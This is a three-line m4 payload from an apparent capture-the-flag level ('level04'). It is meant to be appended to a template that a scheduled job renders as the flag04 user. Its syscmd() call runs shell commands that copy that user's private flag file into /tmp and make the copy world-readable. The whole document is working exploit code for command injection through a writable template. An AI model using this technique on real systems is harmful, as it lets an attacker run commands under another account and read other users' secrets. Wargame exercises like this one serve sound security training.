dnl level04 payload — append this to /var/lib/babel/templates/template.m4
dnl the babel timer renders the template with m4 as flag04; syscmd() runs a shell command.
syscmd(`cat /home/flag04/.flag > /tmp/flag04.txt; chmod 666 /tmp/flag04.txt')
